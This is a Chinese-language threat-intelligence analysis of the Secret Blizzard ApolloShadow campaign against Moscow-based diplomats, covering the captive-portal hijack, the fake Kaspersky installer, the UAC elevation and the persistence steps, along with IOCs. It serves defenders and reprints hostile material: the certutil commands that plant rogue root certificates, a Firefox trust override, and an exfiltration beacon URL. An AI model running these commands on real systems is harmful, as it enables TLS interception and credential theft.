# [APT] Secret Blizzard劫持网络强制门户弹出伪装卡巴斯基证书安装向导诱导驻外使团点击提权案

* **攻击类型**：高危权限诱导 · ISP 级中间人（AiTM）强制门户（Captive Portal）劫持 + 伪造安全证书安装向导诱导下载及 Windows UAC 管理员提权 + 恶意根证书静默植入与 HTTPS/TLS 流量剥离窃密 + 隐藏本地管理员账户持久化
* **活跃时间与地区**：至少自 2024 年起持续活跃，Microsoft Threat Intelligence 于 2025 年 2 月直接观测到本轮行动，2025 年 7 月 31 日正式披露（2025 年 8 月 1 日 Infosecurity Magazine 跟进报道） · 俄罗斯莫斯科（Moscow, Russia）的外国驻俄大使馆、外交使团及其他依赖俄罗斯本地互联网服务提供商（ISP）或电信服务的敏感机构（该组织历史上亦曾利用相似 AiTM 手段伪造 Flash 安装包攻击东欧国家外交部） · Microsoft 研判其借助国家级 ISP 合法监听体系（SORM）实施大规模（large-scale）中间人拦截，但官方报告未公布具体受感染使馆或外交人员数量
* **涉事软件与样本**：
  * **归因组织与别名**：Secret Blizzard（CISA 归因为俄罗斯联邦安全局 FSB Center 16；业内别名：`Turla`、`VENOMOUS BEAR`、`Uroburos`、`Snake`、`Blue Python`、`Wraith`、`ATG26`、`Waterbug`）
  * **恶意软件家族**：`ApolloShadow`（Microsoft Defender Antivirus 检出名：`Trojan:Win64/ApolloShadow`）
  * **伪装载体与端侧文件名**：伪装卡巴斯基反病毒软件（Kaspersky Anti-Virus）证书安装程序，样本名 `CertificateDB.exe`；伪装界面窗口标题 `K Certificate Installation`；二阶段解密释放的 VBScript `%TEMP%\edgB4ACD.vbs`（响应校验头 `MDERPWSAB64B`）；临时证书文件 `C:\Users\<username>\AppData\Local\Temp\crt3C5C.tmp`、`crt53FF.tmp`；Firefox 证书信任偏好文件 `wincert.js`；创建的隐藏本地管理员账户 `UpdatusUser`
  * **恶意域名、C2 IP 与被劫持合法路径**：
    * 恶意投递域名与 IP：`kav-certificates[.]info`、`45.61.149[.]109`
    * 被劫持的 Windows 联网探测地址：`hxxp://www.msftconnecttest[.]com/connecttest.txt` 及 `hxxp://www.msftconnecttest[.]com/redirect`（正常应跳转 `msn[.]com`）
    * 被 AiTM DNS 操纵劫持的信标 URL：`hxxp://timestamp.digicert[.]com/registered`（合法 `timestamp.digicert.com` 存在但 `/registered` 路径本不存在，由 AiTM 劫持至攻击者 C2 返回第二阶段载荷）
  * **样本 SHA-256 哈希**：
    * `13fafb1ae2d5de024e68f2e2fc820bc79ef0690c40dbfd70246bcc394c52ea20`（ApolloShadow）
    * `e94c00fde5bf749ae6db980eff492859d22cacb4bc941ad4ad047dca26fd5616`（ApolloShadow）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：ISP 级中间人（AiTM）拦截与强制门户触发

* **行为序列与强迫交互**：
  1. Secret Blizzard 依托俄罗斯本土互联网服务提供商（ISP）或电信运营商层面的合法监听系统（Microsoft 研判极可能利用了俄罗斯国内的 `System for Operative Investigative Activities` 即 **SORM**），在目标使团终端的网络出入口建立稳定的中间人（AiTM）位置。
  2. 攻击者将使用本地 ISP 链路的目标外交设备强制隔离置于受控的“强制门户（Captive Portal）”状态下（与机场或酒店 Wi-Fi 认证门户机制类似）。
  3. 受害 Windows 设备自动运行内置的联网状态探测服务（Windows Test Connectivity Status Indicator，NCSI），向 `http://www.msftconnecttest[.]com/connecttest.txt` 发起探测并收到异常阻断响应（无网络连接）。
  4. 操作系统随即自动弹起默认浏览器窗口并请求 `http://www.msftconnecttest[.]com/redirect`（正常应跳转至 `msn[.]com`），进入认证门户劫持流程。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术（此阶段由网络层拦截与 Windows 系统原生 NCSI 联网探测自动触发）。

#### 阶段 2：伪造证书错误门户页诱导下载执行 ApolloShadow 及低权限信标

* **行为序列与强迫交互**：
  1. 浏览器访问 `http://www.msftconnecttest[.]com/redirect` 时，被攻击者的 AiTM 位置强行重定向至攻击者控制的恶意域名（如 `kav-certificates[.]info` / `45.61.149[.]109`）。
  2. 恶意强制门户页面向用户展示证书校验错误提示，诱导外交人员认为必须下载安装配套的安全证书工具才能恢复正常网络访问，从而诱使其主动下载并运行伪装为卡巴斯基软件的恶意程序 `CertificateDB.exe`（ApolloShadow）。
  3. 程序运行后首先调用 `GetTokenInformation` 检查当前进程令牌是否已具备完全管理员权限（`TokenElevationTypeFull`）。若当前处于非管理员默认配置（低权限执行路径）：
     - 调用 `GetIpAddrTable` 提取宿主机的本地 IP 与 MAC 地址信息，逐条 Base64 编码并用 `|` 与 `\r\n` 拼接后再次整体 Base64 编码；
     - 将编码串拼入 `t` 参数，向 `hxxp://timestamp.digicert[.]com/registered` 发起 HTTP GET 请求；利用 ISP 层面的 DNS 操纵将请求劫持至攻击者 C2 服务器；
     - 校验 C2 返回响应前 12 字符是否为 `MDERPWSAB64B`，随后使用硬编码 XOR 常量解码文件名 `edgB4ACD.vbs` 写入 `%TEMP%` 目录，并调用 `CreateProcessW` 启动 `wscript` 执行该第二阶段 VBScript 载荷。
* **真实诱骗原话 / 界面文案**：

> **【原文转述话术】**
> * 被重定向的攻击者域名页面向受害者显示证书验证错误（certificate validation error）提示，诱导目标人员下载并运行伪装成卡巴斯基（Kaspersky）证书安装器的 `CertificateDB.exe` 以解决联网认证异常。

![阶段 2 实景（报告原图）：Microsoft 披露的 Secret Blizzard 劫持强制门户诱导下载运行 ApolloShadow 及 DNS 信标完整感染链](../../assets/report_screenshots/p1_perm/www-microsoft-com-2fafdc0bfa_54b7206e.png)

#### 阶段 3：触发 UAC 提权弹窗与伪装卡巴斯基“证书安装进度”界面掩护

* **行为序列与强迫交互**：
  1. 低权限路径载荷执行完毕后，`ApolloShadow` 通过 `ShellExecuteA` 重新拉起自身进程，强行向桌面弹出 Windows **用户账户控制（UAC）提示框**，询问用户是否允许来自未知发布者的该应用对设备进行更改，诱导正在“修复网络证书”的外交人员点击确认放行，以此获取最高管理员权限并绕过 UAC 防护。
  2. 一旦进程以完全管理员权限（`TokenElevationTypeFull`）重新进入高权限执行路径，`ApolloShadow` 立即在前端弹出一个仿冒卡巴斯基风格的图形进度窗口，标题为 **`K Certificate Installation`**，显示“正在安装证书”的加载进度条，用于稳住用户视线，同时另起后台新线程静默执行系统篡改。
* **真实诱骗原话 / 界面文案**：

> **【伪装进度窗口界面标题】**
> * `"K Certificate Installation"`（中文直译：「K 证书安装」，窗口附带持续推进的加载进度条，用于冒充卡巴斯基证书安装向导）
>
> **【原文转述话术】**
> * 触发 Windows UAC 提权对话框，请求受害者允许该未知发布者程序对设备进行更改以继续证书安装。
> * 提权后向前台用户展示“证书正在安装中（certificates are being installed）”的进度窗体，掩护后台恶意线程执行。

![阶段 3 实景（报告原图）：Microsoft 披露的 ApolloShadow (CertificateDB.exe) 令牌检测、UAC 提权及高权限持久化执行流](../../assets/report_screenshots/p1_perm/www-microsoft-com-2fafdc0bfa_aecc095c.png)

#### 阶段 4：静默放宽防火墙、植入恶意根证书及创建隐藏管理员持久化

* **行为序列与强迫交互**：
  1. **将所有网络连接设为专用（Private）并开放高危端口**：
     - 通过修改注册表 `SOFTWARE\Microsoft\Windows NT\CurrentVersion\NetworkList\Profiles` 下所有已连接网络 GUID 的 `Category` 值为 `0`，使其在主机重启后转为 `Private` 网络配置文件以全局放宽防火墙限制；
     - 同步利用 XOR 解码字符串并通过 COM 接口直接启用 Windows 防火墙规则组 `Network Discovery`（网络发现）与 `File and Printer Sharing`（文件和打印机共享），无需重启即可立即开启相关探测与文件共享端口，降低横向移动难度。
  2. **静默写入双层受信任根证书实现 TLS 流量明文剥离**：后台线程将两个恶意根证书以临时文件形式写入 `%TEMP%`（如 `crt3C5C.tmp`、`crt53FF.tmp`），调用 Windows 原生 `certutil.exe` 将其强行导入系统受信任根证书库（`root`）与企业证书库（`ca`），并在执行完毕后立即删除临时文件。
  3. **定向篡改 Firefox 独立证书信任策略**：由于 Firefox 浏览器默认使用独立证书库而不信任 Windows 系统根证书，ApolloShadow 查询注册表定位 Firefox 安装路径并在其偏好配置目录写入 `wincert.js`（启用 `security.enterprise_roots.enabled`），迫使 Firefox 同样信任攻击者植入的恶意根证书。
  4. **创建隐藏本地管理员后门账户并长期窃密**：调用 Windows API `NetUserAdd` 在受害主机创建拥有本地管理员权限的持久化账户 **`UpdatusUser`**，写入硬编码密码并设置密码永不过期。借助已植入的恶意根证书与 ISP 层 AiTM 位置，Secret Blizzard 可对受害外交人员的绝大多数加密流量实施 TLS/SSL 剥离，以明文形式持续窃取网页浏览内容、身份令牌与登录凭据。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段额外文案（所有篡改动作均在「`K Certificate Installation`」伪装加载窗口掩护下由后台线程静默完成）。

---

### 真实样本静态逆向与代码对抗特征

* **1. 进程令牌权限检查与提权分支**：
  * 调用 Windows API `GetTokenInformation` 检查当前进程令牌类型是否包含 `TokenElevationTypeFull`；低权限路径通过 `ShellExecuteA` 自我提权触发 UAC。
* **2. 主机网络信息双重 Base64 编码与 DNS 劫持信标**：
  * 通过 `GetIpAddrTable` 提取接口信息，逐行 Base64 编码并以竖线和换行拼接（示例主机 `172.29.162[.]128 00-15-5D-04-04-1C` 与 `127.0.0[.]1`）：
    ```text
    "|MTcyLjI5LjE2Mi4xMjggMDAtMTUtNUQtMDQtMDQtMUM=|\r\n|MTI3LjAuMC4xIA==|\r\n"
    ```
  * 整串再次 Base64 编码并通过 GET 参数发往伪装 DigiCert 路径：
    ```text
    hxxp://timestamp.digicert[.]com/registered?code=DQBBBBBBBBBOBBBBBBBBBBgBBBBBBBBBny_t???????t=fE1UY3lMakk1TGpFMk1pNHhNamdnTURBdE1UVXROVVF0TURRdE1EUXRNVU09fA0KfE1USTNMakF1TUM0eElBPT18DQo=
    ```
  * 所有关键字符串均采用硬编码常量进行 XOR 编码混淆，用前临时解码、用后重新编码抹除内存痕迹；二阶段载荷响应头校验前 12 字节 `MDERPWSAB64B`，解密后经 `CreateProcessW` 调用 `wscript` 运行 `%TEMP%\edgB4ACD.vbs`。
* **3. 注册表与 COM 防火墙规则篡改明细**：
  * 注册表路径：`SOFTWARE\Microsoft\Windows NT\CurrentVersion\NetworkList\Profiles\<NetworkGUID>\Category` 置为 `0`（Private）。
  * COM 对象启用的防火墙规则组标识符：
    * `FirewallAPI.dll,-32752`（启用 `Network Discovery` 规则组）
    * `FirewallAPI.dll,-28502`（启用 `File and Printer Sharing` 规则组）
* **4. 恶意根证书强行注入与 Firefox 偏好文件篡改**：
  * `certutil` 导入命令（执行后立即删除 `.tmp` 文件）：
    ```cmd
    certutil.exe -f -Enterprise -addstore root "C:\Users\<username>\AppData\Local\Temp\crt3C5C.tmp"
    certutil.exe -f -Enterprise -addstore ca "C:\Users\<username>\AppData\Local\Temp\crt53FF.tmp"
    ```
  * Firefox 偏好配置文件 `wincert.js` 内容：
    ```javascript
    pref("security.enterprise_roots.enabled", true);
    ```
* **5. 持久化本地管理员账户创建**：
  * 调用 Windows API `NetUserAdd` 新增本地管理员账号 `UpdatusUser`（硬编码密码且永不过期）。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Frozen in transit: Secret Blizzard's AiTM campaign against diplomats - Microsoft Security Blog](https://www.microsoft.com/en-us/security/blog/2025/07/31/frozen-in-transit-secret-blizzards-aitm-campaign-against-diplomats)
  * [Secret Blizzard Targets Moscow-Based Embassies in New Espionage Campaign - Infosecurity Magazine](https://www.infosecurity-magazine.com/news/secret-blizzard-moscow-embassies)
